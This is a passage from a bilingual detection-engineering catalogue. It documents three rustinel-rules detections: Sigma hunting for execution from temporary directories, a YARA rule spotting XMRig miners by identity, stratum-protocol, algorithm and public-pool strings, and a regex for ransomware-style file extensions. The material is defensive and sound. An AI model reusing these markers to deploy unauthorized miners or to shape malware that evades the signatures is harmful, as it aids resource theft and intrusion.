Hunting signal for a process executing from a world-writable or temporary location (/tmp, /var/tmp, /dev/shm). Common for dropped payloads and in-memory staging, but build tooling, CI jobs, installers and container entrypoints routinely run from these paths too, so it is a lead for triage and not a standing alert. It makes no claim about masquerading: the path says where the binary ran from, not what it pretends to be.

### 说明

从全局可写或临时位置执行进程的狩猎信号，路径包括 `/tmp`、`/var/tmp`、`/dev/shm`。丢下来的载荷和内存中的落地阶段常从这里跑，但构建工具、CI、安装器和容器入口也经常这样，所以它是分诊线索，不是常驻告警。它对「伪装」不做任何声称：路径只说明二进制从哪跑起来，不说明它假装成谁。

### 使用场景

- 场景：狩猎从临时目录执行的载荷。不应当作常驻告警。
- 命中条件：进程映像位于 `/tmp`、`/var/tmp` 或 `/dev/shm`。
- 噪声：构建、CI、安装器、容器入口都会命中。
- 不覆盖：不表示进程在伪装成别的名字。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_hunting_exec_from_world_writable.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Execution from World-Writable / Temporary Directory (Hunting)
id: 60718293-a4b5-46c7-8fd8-5b6c7d8e9fa6
status: experimental
description: >
  Hunting signal for a process executing from a world-writable or temporary
  location (/tmp, /var/tmp, /dev/shm). Common for dropped payloads and in-memory
  staging, but build tooling, CI jobs, installers and container entrypoints
  routinely run from these paths too, so it is a lead for triage and not a
  standing alert. It makes no claim about masquerading: the path says where the
  binary ran from, not what it pretends to be.
references:
  - https://attack.mitre.org/techniques/T1059/004/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-08
tags:
  - attack.execution
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    Image|startswith:
      - '/tmp/'
      - '/var/tmp/'
      - '/dev/shm/'
  condition: selection
falsepositives:
  - Build systems, package managers and installers that execute helper binaries from temp paths.
  - Container entrypoints and CI jobs that intentionally stage executables in temporary directories.
level: low
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: high
  test_status: atomic
```

## 30. XMRig Coinminer

| 项 | 内容 |
|----|------|
| 引擎 | YARA |
| 级别 | Low（低） |
| 平台 | Linux |
| ATT&CK | T1496 |

### 页面原文

Detects the presence of an XMRig-style cryptominer (Linux ELF binaries) from at least two independent marker classes (identity, pool protocol, algorithm, public pool). A match shows miner software is on disk; it does not prove unauthorized or malicious use, so triage against approved mining before escalating.

### 说明

从至少两类互相独立的标记检测 XMRig 风格挖矿程序（Linux ELF）。标记类包括身份、矿池协议、算法、公共矿池。命中说明磁盘上有矿工程序，不说明这次使用未经授权或是恶意的。升级处置之前，先对照已经批准的挖矿做分诊。

### 使用场景

- 场景：磁盘上出现 XMRig 一类矿工程序。
- 命中条件：YARA 至少命中两类标记。
- 不覆盖：不证明正在挖，也不证明未授权。批准的矿工要先排除。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/yara/linux/lnx_susp_xmrig_coinminer.yar`。下面是该文件全文，检测逻辑在 `condition` 段。

```yara
rule lnx_susp_xmrig_coinminer
{
    meta:
        id = "yara-lnx-xmrig-coinminer"
        description = "Detects the presence of an XMRig-style cryptominer (Linux ELF binaries) from at least two independent marker classes (identity, pool protocol, algorithm, public pool). A match shows miner software is on disk; it does not prove unauthorized or malicious use, so triage against approved mining before escalating."
        author = "rustinel-rules"
        date = "2026-06-04"
        reference = "https://attack.mitre.org/software/S0658/"
        software = "S0658"
        attack = "T1496"
        level = "low"
        severity = "low"
        os = "linux"
        telemetry = "file_scan"
        expected_false_positive_level = "low"
        test_status = "atomic"

    strings:
        // Software identity: the miner names itself.
        $id1 = "xmrig" ascii wide nocase
        $id2 = "donate-level" ascii nocase
        // Pool protocol.
        $proto1 = "stratum+tcp://" ascii nocase
        $proto2 = "stratum+ssl://" ascii nocase
        // Mining algorithm or coin.
        $algo1 = "randomx" ascii nocase
        $algo2 = "cryptonight" ascii nocase
        $algo3 = "monero" ascii nocase
        // Well-known public pools.
        $pool1 = "pool.minexmr" ascii nocase
        $pool2 = "supportxmr" ascii nocase

    condition:
        uint32(0) == 0x464c457f and filesize < 100MB and
        // Two independent marker classes; no single string is sufficient.
        (
            (any of ($id*) and any of ($proto*)) or
            (any of ($id*) and any of ($algo*)) or
            (any of ($proto*) and any of ($algo*)) or
            (any of ($pool*) and any of ($proto*))
        )
}
```

## 31. File Renamed to Ransomware-Style Extension (Linux)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Informational（信息） |
| 平台 | Linux |
| ATT&CK | T1486 |

### 页面原文

Base rule for the mass-rename correlation: a file renamed so that it ends in an extension typical of ransomware (.locked, .encrypted, .crypted, .crypt, .enc, .ransom, .lockbit, .wncry or a variant embedding one of those words). One match is ordinary (a user can name a file anything), so this rule is informational on its own; the correlation "Mass File Rename to Ransomware-Style Extension (Linux)" is the detection. Both load together.

### 说明

这是批量重命名关联的基规则：文件被重命名，新名字以勒索软件典型扩展名结尾。扩展名包括 `.locked`、`.encrypted`、`.crypted`、`.crypt`、`.enc`、`.ransom`、`.lockbit`、`.wncry`，或把这些词嵌进去的变体。一次命中是普通的，用户可以随便起文件名，所以这条规则自己只是 informational。真正的检测是关联规则「Mass File Rename to Ransomware-Style Extension (Linux)」。两条要一起加载。

### 使用场景

- 场景：给批量勒索软件改名规则提供单次事件。不要单独当告警。
- 命中条件：一次重命名的目标扩展名落在上述名单。
- 依赖：和 High 的批量关联规则一起加载。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_rename_lnx_ransomware_extension_base.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: File Renamed to Ransomware-Style Extension (Linux)
id: 8bebbe9b-32c6-4350-a686-7fbd7a55fcbb
status: experimental
description: >
  Base rule for the mass-rename correlation: a file renamed so that it ends in
  an extension typical of ransomware (.locked, .encrypted, .crypted, .crypt,
  .enc, .ransom, .lockbit, .wncry or a variant embedding one of those words).
  One match is ordinary (a user can name a file anything), so this rule is
  informational on its own; the correlation "Mass File Rename to Ransomware-Style
  Extension (Linux)" is the detection. Both load together.
references:
  - https://attack.mitre.org/techniques/T1486/
author: rustinel-rules
date: 2026-10-08
tags:
  - attack.impact
  - attack.t1486
logsource:
  category: file_rename
  product: linux
detection:
  selection:
    TargetFilename|re: '(?i)\.([a-z0-9_-]*(locked|encrypted|crypted|ransom)[a-z0-9_-]*|crypt|enc|lockbit|wncry)$'
  condition: selection
falsepositives:
  - Encryption tools that rename output to .enc or .crypt (gpg, openssl wrappers,
    backup software); the correlation threshold keeps these quiet.
level: informational
rustinel:
  telemetry:
    - file_rename
  expected_false_positive_level: high
  test_status: manual
  test_reason: >
    Fires on every rename in the mass-rename atomic; the correlation rule's atomic
    exercises it and its negative proves ordinary extensions stay quiet.
  tuning:
    - surface: "Image"
      guidance: "Filter the backup or encryption tool that names its output with a covered extension; the correlation threshold is the main control."
    - surface: "TargetFilename"
      guidance: "The extension pattern is a regex; narrow it only after reviewing which names fire in the mass-rename rule."
  negatives:
    - reason: "rename to a backup extension"
      fields:
        TargetFilename: "/home/alice/docs/report.bak"
        Image: "/usr/bin/python3"
    - reason: "rename of an archive"
      fields:
        TargetFilename: "/home/alice/docs/archive.tar.gz"
        Image: "/usr/bin/python3"
    - reason: "extension that merely begins with enc"
      fields:
        TargetFilename: "/home/alice/docs/notes.encoding"
        Image: "/usr/bin/python3"
    - reason: "rename to a temp name"
      fields:
        TargetFilename: "/home/alice/docs/draft.tmp"
        Image: "/usr/bin/python3"
```
